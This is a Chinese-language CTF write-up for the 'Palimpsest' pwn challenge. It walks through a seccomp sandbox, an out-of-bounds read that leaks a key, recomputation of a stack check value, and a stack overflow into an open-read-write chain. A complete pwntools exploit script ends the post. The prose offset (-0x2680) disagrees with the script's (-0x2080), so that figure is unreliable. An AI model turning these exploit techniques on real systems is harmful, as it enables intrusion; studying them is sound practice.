---
title: "Palimpsest｜极客大挑战 WP"
date: "2026-12-12T00:00:00+08:00"
draft: false
summary: "第十七届极客大挑战 Pwn / Week3，Palimpsest 解题记录。"
description: "第十七届极客大挑战 · Pwn / Week3"
author: "Shamirsol / Stimecho"
categories: ["日常学习"]
tags: ["CTF", "Pwn", "极客大挑战"]
competition: "geek-17"
competition_order: 15
challenge: "Palimpsest"
discipline: "Pwn"
week: "Week3"
ShowToc: true
ShowPostNavLinks: true
---

先看看字符串，不出意外的不存在/bin/sh

先看保护和是否有沙箱：

```python
File:     /mnt/hgfs/VM_Share/2026 geek Palimpsest/chall
Arch:     amd64
RELRO:      Full RELRO
Stack:      No canary found
NX:         NX enabled
PIE:        No PIE (0x400000)
Stripped:   No

```

```python
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x01 0x00 0xc000003e  if (A == ARCH_X86_64) goto 0003
 0002: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS
 0003: 0x20 0x00 0x00 0x00000000  A = sys_number
 0004: 0x15 0x00 0x01 0x00000000  if (A != read) goto 0006
 0005: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0006: 0x15 0x00 0x01 0x00000001  if (A != write) goto 0008
 0007: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0008: 0x15 0x00 0x01 0x00000002  if (A != open) goto 0010
 0009: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0010: 0x15 0x00 0x01 0x00000101  if (A != openat) goto 0012
 0011: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0012: 0x15 0x00 0x01 0x00000003  if (A != close) goto 0014
 0013: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0014: 0x15 0x00 0x01 0x0000003c  if (A != exit) goto 0016
 0015: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0016: 0x15 0x00 0x01 0x000000e7  if (A != exit_group) goto 0018
 0017: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0018: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS

```

我们都知道这什么意思,接下来看伪代码

write_recode中的代码片段：

```python
 for ( n1887 = 0; n1887 <= 1887; n1887 += v8 )
  {
    v8 = read(0, &s[n1887 + 160], 0x100u);
    if ( v8 <= 0 )
      break;
  }
```

char s[224]; // [rsp+0h] [rbp-130h] BYREF

可以栈溢出，可以写payload入栈，可以覆盖返回地址。

但是此函数的栈帧中存在V5等于*V7的判断，这两个值不相等就会以16进制打印一些地址或值，然后程序爆炸了，还是要相等。

但是注意，这段代码中存在一处需注意：

```python
write(1, "payload: ", 9u);
  for ( n1887 = 0; n1887 <= 1887; n1887 += v8 )
  {
    v8 = read(0, &s[n1887 + 160], 0x100u);
    if ( v8 <= 0 )
      break;
  }
```

最少从s【160】写起，读160个，如果没读完就留着下次读，下次读还是从之前结束的位置写入，可栈溢出，但是其中有一处会进行类似cancary的检测，检查栈是否因为溢出被更改，下面我狡辩如何绕过这个东西

dump_record函数：

我现在将重点分析

```python
void dump_record()
{
  _QWORD *v0; // [rsp+8h] [rbp-628h] BYREF
  _BYTE dest[1024]; // [rsp+10h] [rbp-620h] BYREF
  _QWORD v2[65]; // [rsp+410h] [rbp-220h] BYREF
  _QWORD *v3; // [rsp+618h] [rbp-18h]
  size_t n; // [rsp+620h] [rbp-10h]
  __int64 v5; // [rsp+628h] [rbp-8h]

  v5 = 0;
  n = 0;
  write(1, "offset: ", 8u);
  if ( (int)read_line((__int64)v2, 0x200u) >= 0 )
  {
    v3 = v2;
    v5 = __isoc23_strtoll(v2, &v0, 0);
    if ( v3 != v0 )
    {
      write(1, "length: ", 8u);
      if ( (int)read_line((__int64)v2, 0x200u) >= 0 )
      {
        v3 = v2;
        n = __isoc23_strtoll(v2, &v0, 0);
        if ( v3 != v0
          && (__int64)n > 0
          && (__int64)n <= 1024
          && (__int64)(v5 + n) <= 64
          && -v5 <= (__int64)(0x8000000 - n) )
        {
          memcpy(dest, (char *)&g_view + v5, n);
          write(1, "record: ", 8u);
          hexdump(dest, (unsigned int)n);
        }
      }
    }
  }
}
```

很好，n在0到1024之间，但是dest长度就是1024，溢出不了，很不好。这里让我给偏移加长度,但是没限制offset非负数，我们可以用它来泄露密钥g_key,只需要偏移是-0x2680就行，这个自己对照符号表地址算一下就行，然后exp里面复现这个函数让exp自己算出来那个必须不变的检测值，我记得叫want还是什么

```python
unsigned __int64 __fastcall audit_mix(__int64 g_key, __int64 n161, __int64 a3)
{
  int n5; // [rsp+1Ch] [rbp-1Ch]
  __int64 v5; // [rsp+20h] [rbp-18h]
  __int64 v6; // [rsp+28h] [rbp-10h]
  unsigned __int64 v7; // [rsp+30h] [rbp-8h]

  v7 = g_key ^ 0xC0FFEE0DD15EA5EDLL;
  v6 = 0x100000001B3LL * n161;
  v5 = 0x9E3779B97F4A7C15LL * a3;
  for ( n5 = 0; n5 <= 5; ++n5 )
  {
    v7 = (v6 + 0x165667B19E3779F9LL) ^ __ROL8__(v7, 7);
    v6 = (v5 + 0x27D4EB2F165667C5LL) ^ __ROL8__(v6, 11);
    v5 = (v7 - 0x61C8864680B583EBLL) ^ __ROL8__(v5, 17);
  }
  return v5 ^ v6 ^ v7;
}
```

这个检测值我实在想不到方法泄露了，只能这样算出来了，然后我就可以在write那个函数进行栈溢出，把返回地址改成resume_context就行了，为啥要这么改？读完其伪代码和汇编后不难发现只要能把返回地址改成它、再在栈上摆好几帧，就能把"一次函数跳转"变成"一串带参数的调用"，相当于程序自己实现了 ROP，而且帧里用的是相对偏移也不需要管ASLR什么的东西，写ORW会方便很多，解题逻辑串联起来了

exp:

```python
from pwn import *
context(arch = 'amd64' , os = 'Linux')
io = process('./chall')
e = ELF('./chall')

# 用越界读拿到 g_key:offset = key 地址 - g_view 地址
g_view_addr = 0x4060C0
key_offset = 0x404040 - g_view_addr
io.sendlineafter(b'> ', b'1')
io.sendlineafter(b'offset: ', str(key_offset).encode())
io.sendlineafter(b'length: ', b'8')
io.recvuntil(b'record: ')
line = io.recvline().strip()
g_key = u64(bytes.fromhex(b''.join(line.split()).decode())[:8])

# audit_mix 的函数逻辑瞎胡闹实现，硬编码的数据全都可以从IDA里面找到
mask = (1 << 64) - 1
resume_context = e.sym['resume_context']
a = 0xc0ffee0dd15ea5ed ^ g_key
b = (0xa1 * 0x100000001b3) & mask
c = (resume_context * 0x9e3779b97f4a7c15) & mask
for _ in range(6):
    a = ((a << 7) | (a >> 57)) & mask
    a ^= (b + 0x165667b19e3779f9) & mask
    b = ((b << 11) | (b >> 53)) & mask
    b ^= (c + 0x27d4eb2f165667c5) & mask
    c = ((c << 17) | (c >> 47)) & mask
    c ^= (a + 0x9e3779b97f4a7c15) & mask
want = (a ^ b ^ c) & mask

# open -> read -> write,各自返回后 resume 到下一帧
plt_open = e.plt['open']
plt_read = e.plt['read']
plt_write = e.plt['write']
plt_exit = e.plt['_exit']

path_off = 0x180
data_off = 0x300
frame0 = 0xa0

f_open = flat(path_off - frame0, 0, 0, 2, plt_open, 0x38, 0, resume_context)
f_read = flat(3, data_off - (frame0 + 0x40), 0x100, 0, plt_read, 0x38, 0, resume_context)
f_write = flat(1, data_off - (frame0 + 0x80), 0x100, 0, plt_write, 0x38, 0, plt_exit)
rop_chain = f_open + f_read + f_write

payload = flat({
    0x40: want,
    0x98: resume_context,
    0xa0: rop_chain,
    path_off: b'/home/ctf/flag\x00',
}, filler = b'\x00').ljust(0x760, b'\x00')

io.sendlineafter(b'> ', b'2')
io.sendafter(b'payload: ', payload)
io.interactive()
```
